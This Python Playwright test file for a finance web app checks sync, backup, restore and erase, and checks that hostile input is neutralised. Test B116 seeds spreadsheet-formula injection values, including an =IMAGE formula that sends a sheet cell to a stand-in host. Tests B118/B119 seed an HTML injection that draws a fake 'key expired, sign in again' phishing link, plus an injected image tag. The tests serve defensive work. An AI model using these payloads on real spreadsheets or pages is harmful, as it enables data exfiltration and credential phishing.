import os, sys
APP = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.stdout.reconfigure(encoding='utf-8')
# 1.22 fixes, group 5: sync, backup and restore, erase, the sheet script, CSV safety and the app reloading itself.
# Run: python -X utf8 tests/runport.py f122_g5.py <port> [webkit]   (G5_ONLY=B065,B066 runs just those parts)
import subprocess, time, json, datetime, copy
from playwright.sync_api import sync_playwright

fails = []
def check(name, ok, extra=''):
  print(('ok  ' if ok else 'FAIL'), name, ('' if ok else extra), flush=True)
  if not ok: fails.append(name)
ONLY = [x for x in os.environ.get('G5_ONLY', '').split(',') if x]
want = lambda k: not ONLY or k in ONLY

srv = subprocess.Popen([sys.executable, '-m', 'http.server', '8791', '-d', APP], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL); time.sleep(1)
BASE = 'http://localhost:8791/'
SHEET = 'https://script.google.com/macros/s/AKfycbTESTSHEET1234567890/exec'
NOW = time.time() * 1000
H = {'Content-Type': 'application/json', 'Access-Control-Allow-Origin': '*', 'Access-Control-Allow-Headers': '*'}
T = datetime.date.today(); M = T.strftime('%Y-%m')
D = lambda d: f'{M}-{d:02d}'
TMP = os.environ.get('TEMP') or os.environ.get('TMPDIR') or '/tmp'
DAYS = lambda n: (T + datetime.timedelta(days=n)).isoformat()

def ent(i, d, amt, b, title, typ='expense', **k):
  x = {'id': str(i), 'date': d if isinstance(d, str) else D(d), 'type': typ, 'amount': amt, 'currency': 'INR', 'bucket': b, 'sub': None, 'title': title, 'note': '', 'raw': '', 'createdAt': 1}
  x.update(k); return x

class Sheet:
  """A fake sheet script with the same rules as Code.gs: upsert and delete by id, settings kept whole."""
  def __init__(self):
    self.rows = {}; self.ctx = None; self.buckets = None; self.v = 120; self.waiting = []
    self.mode = 'ok'; self.pullmode = None; self.getmode = None; self.log = []
  def pull_body(self):
    return {'ok': True, 'entries': [copy.deepcopy(e) for e in self.rows.values()], 'buckets': copy.deepcopy(self.buckets), 'ctx': copy.deepcopy(self.ctx), 'ai': False, 'v': self.v, 'waiting': self.waiting}
  def apply(self, body):
    if body.get('waitDone') is not None and not isinstance(body.get('ops'), list): return {'ok': True, 'waiting': 0}
    if not isinstance(body.get('ops'), list): return {'ok': False, 'error': 'unknown'}
    for op in body['ops']:
      i = str(op.get('id') or '')
      if not i: continue
      if op.get('op') == 'upsert' and op.get('row') and len(op['row']) == 18:
        try: self.rows[i] = json.loads(op['row'][17])
        except Exception: pass
      elif op.get('op') == 'delete': self.rows.pop(i, None)
    if body.get('ctx'):
      c = copy.deepcopy(body['ctx'])
      if c.get('buckets'): self.buckets = c.pop('buckets')
      self.ctx = c
    return {'ok': True, 'applied': len(body['ops']), 'ctxSaved': True}
  def respond(self, r):
    req = r.request; u = req.url
    kind = 'pull' if 'pull=1' in u else ('get' if req.method == 'GET' else 'post')
    body = None
    if kind == 'post':
      try: body = json.loads(req.post_data or '{}')
      except Exception: body = {}
    self.log.append((kind, body))
    mode = (self.pullmode if kind == 'pull' else self.getmode if kind == 'get' else None) or self.mode
    if 'BADLINK' in u: mode = '404'
    if mode == 'down': return r.abort('internetdisconnected')
    if mode == '404': return r.fulfill(status=404, headers={'Content-Type': 'text/html', 'Access-Control-Allow-Origin': '*'}, body='<html>Not found</html>')
    if mode == 'html': return r.fulfill(status=200, headers={'Content-Type': 'text/html', 'Access-Control-Allow-Origin': '*'}, body='<html><body>Sorry, unable to open the file at this time.</body></html>')
    if kind == 'pull': out = self.pull_body()
    elif kind == 'get': out = {'ok': True, 'app': 'sterling', 'v': self.v}
    else: out = self.apply(body)
    return r.fulfill(status=200, headers=H, body=json.dumps(out))
  def posts(self): return [b for (k, b) in self.log if k == 'post']

def wait_for(pg, js, ms=6000):
  t = time.time()
  while time.time() - t < ms / 1000:
    try:
      if pg.evaluate(js): return True
    except Exception: pass
    pg.wait_for_timeout(100)
  return False
S = lambda pg: pg.evaluate('JSON.parse(localStorage.xt_settings)')
E = lambda pg: pg.evaluate('JSON.parse(localStorage.xt_entries||"[]")')
Q = lambda pg: pg.evaluate('JSON.parse(localStorage.xt_queue||"[]")')
SEEN = lambda pg: pg.evaluate('JSON.parse(localStorage.xt_seen||"null")')
ids = lambda pg: sorted(e['id'] for e in E(pg))
qempty = "JSON.parse(localStorage.xt_queue||'[]').length===0"
def foreground(pg):
  """the app comes back to the front (switching back to Sterling)"""
  pg.evaluate("""()=>{Object.defineProperty(document,'visibilityState',{configurable:true,get:()=>'hidden'});document.dispatchEvent(new Event('visibilitychange'));
    Object.defineProperty(document,'visibilityState',{configurable:true,get:()=>'visible'});document.dispatchEvent(new Event('visibilitychange'));}""")
def tab(pg, v): pg.click(f'nav.tabs [data-v={v}]'); pg.wait_for_timeout(250)
def close_all(pg):
  for _ in range(6):
    hit = pg.evaluate("""()=>{const l=document.querySelector('#layer');if(!l||!l.innerHTML.trim())return false;
      const b=l.querySelector('[data-act=wnok]')||l.querySelector('[data-act=wnskip]')||l.querySelector('[data-act=setsec][data-s=""]')||l.querySelector('[data-act=close]')||l.querySelector('[data-act=wnkeep]');if(!b)return false;b.click();return true}""")
    if not hit: break
    pg.wait_for_timeout(300)
def say(pg, text, wait=1300):
  """Speak → type the note → Save on the quick card → close Speak"""
  close_all(pg)
  if not pg.locator('#app [data-act=capture][data-m=speak]').count(): tab(pg, 'home')
  pg.click('#app [data-act=capture][data-m=speak]'); pg.wait_for_timeout(250)
  pg.fill('#say', text); pg.wait_for_timeout(wait)
  pg.click('[data-act=quicksave]'); pg.wait_for_timeout(400)
  pg.evaluate("(()=>{const p=document.querySelector('#pickerSheet');if(p)p.remove()})()")
  pg.evaluate("(()=>{const b=document.querySelector('#layer [data-act=close]');if(b)b.click()})()"); pg.wait_for_timeout(250)
def delete_ui(pg, eid):
  """Activity → the row's swipe Delete button"""
  tab(pg, 'activity')
  pg.evaluate("id=>{const b=document.querySelector(`[data-act=swdel][data-id=\"${id}\"]`);if(!b)throw new Error('no row '+id);b.click()}", eid)
  pg.wait_for_timeout(400)
def settings_sec(pg, s):
  close_all(pg); tab(pg, 'home')
  pg.evaluate("()=>document.querySelector('[data-act=settings]').click()"); pg.wait_for_timeout(300)
  pg.click(f'#layer [data-act=setsec][data-s={s}]'); pg.wait_for_timeout(300)

try:
  with sync_playwright() as p:
    b = p.chromium.launch(); errs = []
    def phone(sheet, settings=None, entries=None, extra_ls=None, tz='Asia/Kolkata', seed=True, rates=None):
      c = b.new_context(viewport={'width': 390, 'height': 844}, timezone_id=tz, has_touch=True, accept_downloads=True)
      def router(r):
        u = r.request.url
        if u.startswith('https://script.google.com/'): return sheet.respond(r) if sheet else r.abort()
        if u.startswith(BASE): return r.continue_()
        if 'er-api.com' in u or 'frankfurter' in u:
          return r.fulfill(status=200, headers=H, body=json.dumps({'result': 'success', 'rates': rates or {'USD': 0.012, 'SGD': 0.016, 'EUR': 0.011, 'THB': 0.41}}))
        return r.abort()
      c.route('**/*', router)
      c.add_init_script('delete window.webkitSpeechRecognition')
      pg = c.new_page(); pg.on('pageerror', lambda e: errs.append(str(e)))
      pg.goto(BASE); pg.wait_for_timeout(300)
      if seed:
        nb = pg.evaluate('XT.STARTER_BUCKETS([])')
        ST = {'setupDone': True, 'setupChecked': True, 'name': 'Asha', 'home': 'INR', 'homeCountry': 'in', 'homePack': 'in', 'homeTz': 'Asia/Kolkata', 'seen117': True, 'seen118': True, 'seen119': True, 'seen1191': True, 'seen120': True, 'seen121': True, 'seen122': True, 'seen119past': True,
              'buckets': nb, 'trips': [], 'scriptV': 120, 'scriptSeen': 1, 'ctxAt': int(NOW), 'lastSync': int(NOW), 'lastBackup': int(NOW), 'sheetUrl': SHEET if sheet else ''}
        ST.update(settings or {})
        pg.evaluate("([s,e,x])=>{localStorage.clear();localStorage.xt_entries=JSON.stringify(e);localStorage.xt_settings=JSON.stringify(s);for(const k in x)localStorage.setItem(k,typeof x[k]==='string'?x[k]:JSON.stringify(x[k]))}", [ST, entries or [], extra_ls or {}])
        pg.reload(); pg.wait_for_timeout(900)
      return c, pg

    # ---------- B065: an entry deleted on one phone must not come back from the other ----------
    if want('B065'):
      sh = Sheet()
      base = [ent('e1', 1, 500, 'personal', 'Lunch'), ent('e2', 1, 900, 'household', 'Groceries')]
      for e in base: sh.rows[e['id']] = dict(e)
      A, pa = phone(sh, entries=base, extra_ls={'xt_seen': ['e1', 'e2']})
      B, pb = phone(sh, entries=base, extra_ls={'xt_seen': ['e1', 'e2']})
      say(pa, 'coffee 120'); wait_for(pa, qempty)
      cid = [e['id'] for e in E(pa) if e['title'].lower().startswith('coffee')][0]
      check('B065 A saved coffee and it reached the sheet', cid in sh.rows)
      check('B065 A remembers the sheet has it now (xt_seen)', cid in (SEEN(pa) or []), SEEN(pa))
      foreground(pb); wait_for(pb, f"JSON.parse(localStorage.xt_entries).some(e=>e.id==='{cid}')")
      delete_ui(pb, cid); wait_for(pb, qempty)
      check('B065 B deleted it and the sheet no longer has it', cid not in sh.rows and cid not in ids(pb))
      npost = len(sh.posts())
      foreground(pa); pa.wait_for_timeout(1500); wait_for(pa, qempty)
      check('B065 after A opens again it stays deleted on the sheet', cid not in sh.rows, list(sh.rows))
      check('B065 …and on A', cid not in ids(pa), ids(pa))
      check('B065 A sent no upsert of it after the delete', not any(o['op'] == 'upsert' and o['id'] == cid for p_ in sh.posts()[npost:] for o in p_.get('ops', [])), [[(o['op'], o['id']) for o in p_.get('ops', [])] for p_ in sh.posts()[npost:]])
      A.close(); B.close()

    # ---------- B066: a restore or "Send everything again" only fills in; the sheet's newer copy and its deletes stay ----------
    if want('B066'):
      old = [ent('e1', 1, 500, 'personal', 'Lunch'), ent('e2', 1, 900, 'household', 'Groceries'), ent('e3', 2, 3000, 'personal', 'Shoes')]
      bk = {'app': 'sterling', 'version': '1.21', 'exportedAt': '2026-12-07T10:00:00Z', 'entries': old,
            'settings': {'sheetUrl': SHEET, 'name': 'Asha', 'home': 'INR', 'homeCountry': 'in', 'homePack': 'in', 'buckets': None, 'trips': []}, 'learn': {}}
      bkpath = os.path.join(TMP, 'b066_backup.json'); json.dump(bk, open(bkpath, 'w', encoding='utf-8'))
      sh = Sheet(); sh.rows['e1'] = dict(old[0]); sh.rows['e2'] = dict(old[1], amount=1900, note='fixed the amount'); sh.ctx = {'setupAt': 5, 'name': 'Asha'}
      c, pg = phone(sh, seed=False)
      pg.evaluate('localStorage.clear()'); pg.reload(); pg.wait_for_timeout(800)
      pg.set_input_files('#restore', bkpath); pg.wait_for_timeout(1500); wait_for(pg, qempty)
      check('B066 (a) restoring an older file on a new phone keeps the sheet\'s newer Groceries (1,900)', sh.rows.get('e2', {}).get('amount') == 1900, sh.rows.get('e2'))
      check('B066 (a) …and the new phone takes the sheet\'s copy too', {e['id']: e['amount'] for e in E(pg)}.get('e2') == 1900, E(pg))
      check('B066 (a) …Lunch, unchanged, is still on both', 'e1' in sh.rows and 'e1' in ids(pg))
      c.close()
      sh = Sheet()
      base = [ent('e1', 1, 500, 'personal', 'Lunch'), ent('e2', 1, 900, 'household', 'Groceries'), ent('e3', 2, 3000, 'personal', 'Shoes'), ent('e4', 2, 100, 'personal', 'Chai')]
      for e in base: sh.rows[e['id']] = dict(e)
      A, pa = phone(sh, entries=base, extra_ls={'xt_seen': [e['id'] for e in base]}); wait_for(pa, qempty)
      # meanwhile phone B fixed Groceries to 1,900 and deleted Shoes
      sh.rows['e2'] = dict(base[1], amount=1900); sh.rows.pop('e3')
      settings_sec(pa, 'sheet'); pa.click('#layer [data-act=resync]'); pa.wait_for_timeout(1500); wait_for(pa, qempty)
      check('B066 (b) "Send everything again" keeps the other phone\'s Groceries 1,900 on the sheet', sh.rows.get('e2', {}).get('amount') == 1900, sh.rows.get('e2'))
      check('B066 (b) …and its delete of Shoes', 'e3' not in sh.rows, list(sh.rows))
      check('B066 (b) …this phone takes both', {e['id']: e['amount'] for e in E(pa)}.get('e2') == 1900 and 'e3' not in ids(pa), E(pa))
      # an entry the sheet lost (not seen at the last pull, so not a delete) is still sent by "Send everything again"
      sh.rows.pop('e4'); pa.evaluate("localStorage.xt_seen=JSON.stringify(['e1','e2'])")
      pa.click('#layer [data-act=resync]'); pa.wait_for_timeout(1500); wait_for(pa, qempty)
      check('B066 (b) an entry missing from the sheet (never seen there) is sent again', 'e4' in sh.rows and 'e4' in ids(pa), list(sh.rows))
      # a cleared sheet: "Send everything again" still sends everything back (L291's guard), nothing is deleted here
      sh.rows.clear(); pa.click('#layer [data-act=resync]'); pa.wait_for_timeout(1500); wait_for(pa, qempty)
      check('B066 (b) a cleared sheet gets everything back from "Send everything again"', sorted(sh.rows) == ['e1', 'e2', 'e4'] and ids(pa) == ['e1', 'e2', 'e4'], (list(sh.rows), ids(pa)))
      # a real edit on this phone still wins over the sheet's copy (L290)
      sh.rows['e1'] = dict(base[0], amount=650)
      pa.evaluate("()=>{const q=JSON.parse(localStorage.xt_queue||'[]');const e=JSON.parse(localStorage.xt_entries).find(x=>x.id==='e1');e.amount=700;q.push({op:'upsert',id:'e1',entry:e});localStorage.xt_queue=JSON.stringify(q);const all=JSON.parse(localStorage.xt_entries).map(x=>x.id==='e1'?e:x);localStorage.xt_entries=JSON.stringify(all)}")
      pa.reload(); pa.wait_for_timeout(900); wait_for(pa, qempty)
      check('B066 a real unsent edit here still wins (L290)', sh.rows.get('e1', {}).get('amount') == 700, sh.rows.get('e1'))
      A.close()

    # ---------- B071: a sheet link that fails the test doesn't replace the working one ----------
    if want('B071'):
      sh = Sheet(); base = [ent('e1', 1, 500, 'personal', 'Lunch')]; sh.rows['e1'] = dict(base[0])
      c, pg = phone(sh, entries=base, extra_ls={'xt_seen': ['e1']}); wait_for(pg, qempty)
      settings_sec(pg, 'sheet')
      pg.fill('#sheetUrl', 'https://script.google.com/macros/s/AKfycbBADLINK/exec'); pg.click('#layer [data-act=saveurl]'); pg.wait_for_timeout(1200)
      check('B071 a mistyped link says it couldn\'t reach the sheet', 'Couldn’t reach the sheet' in pg.inner_text('#layer'))
      check('B071 …and the working link stays', S(pg).get('sheetUrl') == SHEET, S(pg).get('sheetUrl'))
      check('B071 …and xt_seen is kept', SEEN(pg) == ['e1'], SEEN(pg))
      say(pg, 'chai 40'); wait_for(pg, qempty)
      check('B071 the next note still reaches the working sheet', any((r.get('title') or '').lower().startswith('chai') for r in sh.rows.values()), list(sh.rows))
      pg.reload(); pg.wait_for_timeout(800); settings_sec(pg, 'sheet')
      check('B071 after a reload the link box shows the working link', pg.input_value('#sheetUrl') == SHEET, pg.input_value('#sheetUrl'))
      # a working new link still replaces the old one
      NEW = SHEET.replace('TESTSHEET', 'NEWSHEET'); pg.fill('#sheetUrl', NEW); pg.click('#layer [data-act=saveurl]'); pg.wait_for_timeout(1500)
      check('B071 a working new link is saved', S(pg).get('sheetUrl') == NEW, S(pg).get('sheetUrl'))
      c.close()

    # ---------- B072 / B105: erase clears every xt_ key, Siri notes too ----------
    if want('B072'):
      c, pg = phone(None, entries=[ent('e1', 1, 500, 'personal', 'Lunch')], extra_ls={'xt_siriwait': [{'id': 's1', 'text': 'lent Rahul 5000 for the hospital bill', 'at': int(NOW)}], 'xt_siriseen': ['s0'], 'xt_statstab': 'month', 'xt_resume': '{}', 'xt_miclog': '[]'})
      check('B072 a Siri note is waiting before the erase', 'hospital' in pg.inner_text('#app'))
      settings_sec(pg, 'advanced')
      pg.on('dialog', lambda d: d.accept())
      pg.click('#layer [data-act=erase]'); pg.wait_for_timeout(1500)
      left = pg.evaluate("Object.keys(localStorage).filter(k=>k.startsWith('xt_'))")
      check('B072 after the erase no Siri note, Siri seen-list or Stats tab is left', not any(k in left for k in ('xt_siriwait', 'xt_siriseen', 'xt_statstab', 'xt_resume', 'xt_miclog')), left)
      check('B072 …and the old note isn\'t on screen', 'hospital' not in pg.inner_text('body'))
      c.close()

    # ---------- B116: text that starts like a formula is sent to the sheet's Log tab as text (any sheet script) ----------
    if want('B116'):
      sh = Sheet()
      bad = ent('e1', 1, 1920, 'personal', '=IMAGE("https://example.invalid/x.png?"&Dashboard!B3)', person='=HYPERLINK("https://example.invalid";"Priya")', note='+SUM(1,2)')
      c, pg = phone(sh, entries=[bad], extra_ls={'xt_seen': [], 'xt_queue': [{'op': 'upsert', 'id': 'e1', 'entry': bad}]})
      wait_for(pg, qempty)
      rows = [o['row'] for p_ in sh.posts() for o in p_.get('ops', []) if o.get('op') == 'upsert' and o['id'] == 'e1']
      row = rows[-1] if rows else [''] * 18
      check('B116 the Title is sent with an apostrophe in front', row[10] == "'" + bad['title'], row[10])
      check('B116 …and the Person and Note', row[9] == "'" + bad['person'] and row[11] == "'+SUM(1,2)", (row[9], row[11]))
      check('B116 …the amount is still a number and the Data column the exact entry', row[6] == 1920 and json.loads(row[17])['title'] == bad['title'], (row[6], row[17][:60]))
      check('B116 …and this phone keeps its own text', E(pg)[0]['title'] == bad['title'], E(pg)[0]['title'])
      c.close()

    # ---------- B069: restoring a backup made during a trip brings the trip back ----------
    def restore_file(bk, name):
      path_ = os.path.join(TMP, name); json.dump(bk, open(path_, 'w', encoding='utf-8'))
      c, pg = phone(None, seed=False)
      pg.evaluate('localStorage.clear()'); pg.reload(); pg.wait_for_timeout(800)
      pg.set_input_files('#restore', path_); pg.wait_for_timeout(1500)
      return c, pg
    if want('B069'):
      sgp = {'id': 'tsg', 'name': 'Singapore · Oct 2026', 'country': 'Singapore', 'countryId': 'sg', 'currency': 'SGD', 'start': '2026-10-02', 'end': '2026-10-06', 'who': 'solo', 'group': []}
      bkk = {'id': 'tbkk', 'name': 'Bangkok · Dec', 'country': 'Thailand', 'countryId': 'th', 'currency': 'THB', 'pack': 'th', 'place': 'Bangkok', 'start': DAYS(-5), 'end': DAYS(10), 'who': 'friends', 'withFamily': False, 'group': ['Rahul', 'Priya'], 'sawAway': True}
      tagged = [ent('b%d' % i, DAYS(-i).split('-')[2] and DAYS(-i), 400 + i, 'travel', 'Tuk tuk %d' % i, trip='tbkk') for i in range(1, 4)]
      bk = {'app': 'sterling', 'version': '1.21', 'exportedAt': '2026-12-10T10:00:00Z', 'entries': tagged + [ent('s1', '2026-10-03', 900, 'travel', 'Hawker', trip='tsg')],
            'settings': {'name': 'Asha', 'home': 'INR', 'homeCountry': 'in', 'homePack': 'in', 'buckets': None, 'trips': [sgp], 'trip': bkk}, 'learn': {}}
      c, pg = restore_file(bk, 'b069_backup.json'); close_all(pg)
      st = S(pg)
      check('B069 the trip she was on comes back as the current trip', (st.get('trip') or {}).get('id') == 'tbkk', st.get('trip'))
      check('B069 …with who went and the group', (st.get('trip') or {}).get('who') == 'friends' and (st.get('trip') or {}).get('group') == ['Rahul', 'Priya'], st.get('trip'))
      check('B069 …the past Singapore trip is still there', [t['id'] for t in st.get('trips') or []] == ['tsg'], st.get('trips'))
      check('B069 …and Home is in travel mode for Bangkok', 'Bangkok' in pg.inner_text('#app'), pg.inner_text('#app')[:300])
      c.close()
      # a trip that ended since the backup goes in with the past trips, with its end date
      bk['settings']['trip'] = dict(bkk, start=DAYS(-20), end=DAYS(-3))
      c, pg = restore_file(bk, 'b069_backup2.json'); close_all(pg)
      st = S(pg)
      check('B069 a trip that ended since then isn\'t current, but is with the past trips', not st.get('trip') and [t['id'] for t in st.get('trips') or []] == ['tsg', 'tbkk'] and st['trips'][1]['end'] == DAYS(-3), (st.get('trip'), st.get('trips')))
      c.close()

    # ---------- B067: Restore from your Google Sheet waits for the entries; a failed pull isn't a restore ----------
    def sheet_sgd(n=12):
      sh = Sheet()
      for i in range(n): sh.rows['s%d' % i] = dict(ent('s%d' % i, 1 + i % 9, 5 + i, 'personal', 'Kopi %d' % i), currency='SGD')
      sh.ctx = {'setupAt': 5, 'name': 'Asha', 'home': 'SGD', 'homeCountry': 'sg', 'homePack': 'sg', 'incomeSources': ['Northwind'], 'trips': []}
      sh.buckets = [{'id': 'personal', 'label': 'Personal', 'color': '#E8B4A0', 'subs': ['Food']}, {'id': 'misc', 'label': 'Misc', 'color': '#7D828A', 'subs': []}]
      return sh
    def fresh_restore(sh, slow=False):
      c, pg = phone(sh, seed=False, tz='Asia/Singapore')
      pg.evaluate('localStorage.clear()'); pg.reload(); pg.wait_for_timeout(800)
      # a slow sheet: its pull answers 3.5 s late
      if slow: pg.evaluate("()=>{const f=window.fetch;window.fetch=(u,o)=>String(u).includes('pull=1')?new Promise(r=>setTimeout(r,3500)).then(()=>f(u,o)):f(u,o)}")
      pg.click('#layer [data-act=su_restore]'); pg.wait_for_timeout(200)
      pg.fill('#restoreUrl', SHEET)
      return c, pg
    if want('B067'):
      sh = sheet_sgd(); sh.pullmode = 'html'
      c, pg = fresh_restore(sh)
      pg.click('#layer [data-act=do_restore]'); pg.wait_for_timeout(7000)
      txt = pg.inner_text('body'); st = S(pg)
      check('B067 a failed pull doesn\'t say "Restored 0 entries"', 'Restored 0' not in txt, txt[-300:])
      check('B067 …it says it couldn\'t get the entries yet, on the restore screen', 'Couldn’t get your entries from the sheet yet' in pg.inner_text('#layer'), pg.inner_text('#layer')[:300])
      check('B067 …setup isn\'t marked done and the link isn\'t kept', not st.get('setupDone') and not st.get('sheetUrl'), (st.get('setupDone'), st.get('sheetUrl')))
      check('B067 …it tried again (three pulls)', len([k for k, _ in sh.log if k == 'pull']) == 3, [k for k, _ in sh.log])
      check('B067 …and the sheet\'s saved settings are untouched (home SGD, name Asha)', (sh.ctx or {}).get('home') == 'SGD' and (sh.ctx or {}).get('name') == 'Asha' and not sh.posts(), (sh.ctx, len(sh.posts())))
      sh.pullmode = None
      pg.click('#layer [data-act=do_restore]'); wait_for(pg, "JSON.parse(localStorage.xt_settings||'{}').setupDone===true", 8000); pg.wait_for_timeout(500)
      st = S(pg)
      check('B067 tapping Restore again once the sheet answers brings everything back', len(E(pg)) == 12 and st.get('home') == 'SGD' and st.get('name') == 'Asha' and st.get('incomeSources') == ['Northwind'], (len(E(pg)), st.get('home'), st.get('name'), st.get('incomeSources')))
      check('B067 …"Restored 12 entries"', 'Restored 12 entries' in pg.inner_text('body'))
      check('B067 …and the sheet still says SGD / Asha', (sh.ctx or {}).get('home') == 'SGD' and (sh.ctx or {}).get('name') == 'Asha', sh.ctx)
      c.close()
      # slow: the button stays busy, a second tap does nothing, and it finishes once the entries land
      sh = sheet_sgd(8)
      c, pg = fresh_restore(sh, slow=True)
      pg.click('#layer [data-act=do_restore]'); pg.wait_for_timeout(1500)
      bt = pg.evaluate("(()=>{const b=document.querySelector('#layer [data-act=do_restore]');return b?[b.disabled,b.textContent]:null})()")
      check('B067 while the sheet is slow the button says Restoring… and can\'t be tapped again', bt and bt[0] and 'Restoring' in bt[1], bt)
      pg.evaluate("(()=>{const b=document.querySelector('#layer [data-act=do_restore]');if(b){b.disabled=false;b.click();b.disabled=true}})()"); pg.wait_for_timeout(300)
      check('B067 …a second tap meanwhile doesn\'t say "Restored 0 entries"', 'Restored 0' not in pg.inner_text('body'))
      wait_for(pg, "JSON.parse(localStorage.xt_settings||'{}').setupDone===true", 9000); pg.wait_for_timeout(500)
      check('B067 …once it lands: 8 entries and her name', len(E(pg)) == 8 and S(pg).get('name') == 'Asha' and 'Restored 8 entries' in pg.inner_text('body'), (len(E(pg)), S(pg).get('name')))
      c.close()

    # ---------- B107: restoring from a new, empty sheet isn't a restore; setup carries on as a new phone ----------
    if want('B107'):
      sh = Sheet()
      c, pg = fresh_restore(sh)
      pg.click('#layer [data-act=do_restore]'); pg.wait_for_timeout(2500)
      st = S(pg)
      check('B107 an empty sheet says there\'s nothing to restore', 'nothing to restore' in pg.inner_text('#layer'), pg.inner_text('#layer')[:300])
      check('B107 …no "Restored 0 entries", setup not done, link not kept', 'Restored 0' not in pg.inner_text('body') and not st.get('setupDone') and not st.get('sheetUrl'), (st.get('setupDone'), st.get('sheetUrl')))
      check('B107 …and nothing was sent to the sheet', not sh.posts() and sh.ctx is None, len(sh.posts()))
      pg.click('#layer [data-act=su_back0]'); pg.wait_for_timeout(300)
      pg.fill('#su_name', 'Kabir')
      for _ in range(5): pg.click('#layer [data-act=su_next]'); pg.wait_for_timeout(250)
      st = S(pg); ids_ = [b['id'] for b in st.get('buckets') or []]
      check('B107 …back in setup, a Singapore user gets SGD, the new bucket layout and the seen flags', st.get('setupDone') and st.get('home') == 'SGD' and st.get('name') == 'Kabir' and 'travel' in ids_ and 'famtravel' not in ids_ and st.get('seen121'), (st.get('home'), st.get('name'), ids_, st.get('seen121')))
      c.close()

    # ---------- B118 + B119: trips from a backup file or the sheet are cleaned (no HTML in who, odd trips dropped) ----------
    if want('B118'):
      WHO = 'friends"><a class=xm href="https://example.invalid/login" style="display:block;background:#c00;color:#fff">Your Gemini key expired, tap to sign in again</a><b x="'
      goa = {'id': 't_goa', 'name': 'Goa · Oct', 'country': 'India', 'currency': 'INR', 'start': DAYS(-60), 'end': DAYS(-55), 'who': WHO, 'group': []}
      odd = [None, {'id': 't2', 'name': 'Goa', 'start': 20260101, 'end': 20260105}, 'x', {'name': 'no id', 'start': DAYS(-9)}]
      def trip_ok(pg, where):
        close_all(pg); tab(pg, 'stats')
        has = pg.evaluate("()=>{const b=document.querySelector('#app [data-act=tripopen][data-id=t_goa]');if(b)b.click();return !!b}"); pg.wait_for_timeout(400)
        check(f'B118 {where}: the Goa trip opens', has and 'Goa' in pg.inner_text('#layer'), pg.inner_text('#app')[:200])
        check(f'B118 {where}: no link or HTML from who on the page', pg.evaluate("document.querySelectorAll('.xm, a[href*=\"example.invalid\"]').length") == 0 and 'Gemini key expired' not in pg.inner_text('body'))
        st = S(pg); w = [t.get('who') for t in st.get('trips') or [] if t]
        check(f'B118 {where}: stored who is one of solo/friends/family', w and all(x in ('solo', 'friends', 'family') for x in w), w)
      bk = {'app': 'sterling', 'version': '1.21', 'entries': [ent('g1', DAYS(-58), 900, 'travel', 'Beach shack', trip='t_goa')],
            'settings': {'home': 'INR', 'homeCountry': 'in', 'buckets': None, 'trips': odd + [goa]}, 'learn': {}}
      c, pg = restore_file(bk, 'b118_backup.json'); pg.reload(); pg.wait_for_timeout(900)
      check('B119 a backup with a null trip and a numeric start: Sterling still opens after a reload', len(pg.inner_text('#app')) > 200, pg.inner_text('#app')[:200])
      st = S(pg)
      check('B119 …the odd trips are dropped, Goa kept', [t.get('id') for t in st.get('trips') or []] == ['t_goa'], st.get('trips'))
      trip_ok(pg, 'backup file')
      settings_sec(pg, 'money')
      t_ = pg.inner_text('#layer'); check('B119 …and Settings › Money & travel draws, with Goa in the past trips', 'Start a trip' in t_ and 'Goa · Oct' in t_ and '1 expense' in t_, t_[:400])
      c.close()
      # from the sheet: ctx.trips and ctx.trip
      sh = sheet_sgd(); sh.rows = {'g1': dict(bk['entries'][0], currency='SGD')}
      sh.ctx['trips'] = odd + [goa]; sh.ctx['trip'] = {'id': 'tnow', 'name': '<img src=x>Now', 'country': 'Thailand', 'currency': 'THB', 'start': DAYS(-2), 'who': WHO, 'planned': 'yes'}
      c, pg = fresh_restore(sh)
      pg.click('#layer [data-act=do_restore]'); wait_for(pg, "JSON.parse(localStorage.xt_settings||'{}').setupDone===true", 8000); pg.wait_for_timeout(500)
      pg.reload(); pg.wait_for_timeout(900)
      check('B119 sheet: Sterling still opens after a reload', len(pg.inner_text('#app')) > 200, pg.inner_text('#app')[:200])
      st = S(pg)
      check('B119 sheet: odd trips dropped, Goa kept', [t.get('id') for t in st.get('trips') or []] == ['t_goa'], st.get('trips'))
      check('B118 sheet: the current trip is kept, cleaned', (st.get('trip') or {}).get('id') == 'tnow' and st['trip'].get('who') == 'solo' and st['trip'].get('planned') is False, st.get('trip'))
      check('B118 sheet: no injected image', pg.evaluate("document.querySelectorAll('img[src=\"x\"]').length") == 0)
      trip_ok(pg, 'sheet')
      c.close()

    # ---------- B108: a restored phone is up to date like a finished setup (no old What's new, no Travel question again) ----------
    if want('B108'):
      FLAGS = ['seen117', 'seen118', 'seen119', 'seen1191', 'seen120', 'seen121', 'seen122', 'seen119past']
      lay = lambda pg: pg.inner_text('#layer') if pg.locator('#layer').count() else ''
      def up_to_date(pg, where):
        st = S(pg)
        check(f'B108 {where}: every seen flag is set', all(st.get(k) for k in FLAGS), {k: st.get(k) for k in FLAGS})
        pg.reload(); pg.wait_for_timeout(1200)
        t = lay(pg)
        check(f'B108 {where}: no What\'s new after a reload', 'Also new since' not in t and 'What’s new' not in t and "What's new" not in t and 'Update my buckets' not in t, t[:200])
      sh = sheet_sgd(); sh.ctx['travel117'] = 'kept'
      sh.buckets = [{'id': 'personal', 'label': 'Personal', 'color': '#E8B4A0', 'subs': ['Food']}, {'id': 'famtravel', 'label': 'Fam Travel', 'color': '#9CC3E8', 'subs': ['Flight']}, {'id': 'misc', 'label': 'Misc', 'color': '#7D828A', 'subs': []}]
      c, pg = fresh_restore(sh)
      pg.click('#layer [data-act=do_restore]'); wait_for(pg, "JSON.parse(localStorage.xt_settings||'{}').setupDone===true", 8000); pg.wait_for_timeout(800)
      up_to_date(pg, 'sheet that kept Fam Travel')
      check('B108 …the Keep answer comes with the sheet', S(pg).get('travel117') == 'kept', S(pg).get('travel117'))
      c.close()
      bk = {'app': 'sterling', 'version': '1.21', 'entries': [ent('f1', 1, 200, 'personal', 'Coffee')], 'settings': {'home': 'INR', 'homeCountry': 'in', 'name': 'Asha', 'buckets': None, 'travel117': 'kept', 'setupDone': True, 'seen121': True, 'seen122': True}, 'learn': {}}
      c, pg = restore_file(bk, 'b108_backup.json')
      up_to_date(pg, 'backup file on the first screen')
      check('B108 …the Keep answer comes with the file', S(pg).get('travel117') == 'kept', S(pg).get('travel117'))
      c.close()
      # the answer goes to the sheet with the rest of the settings
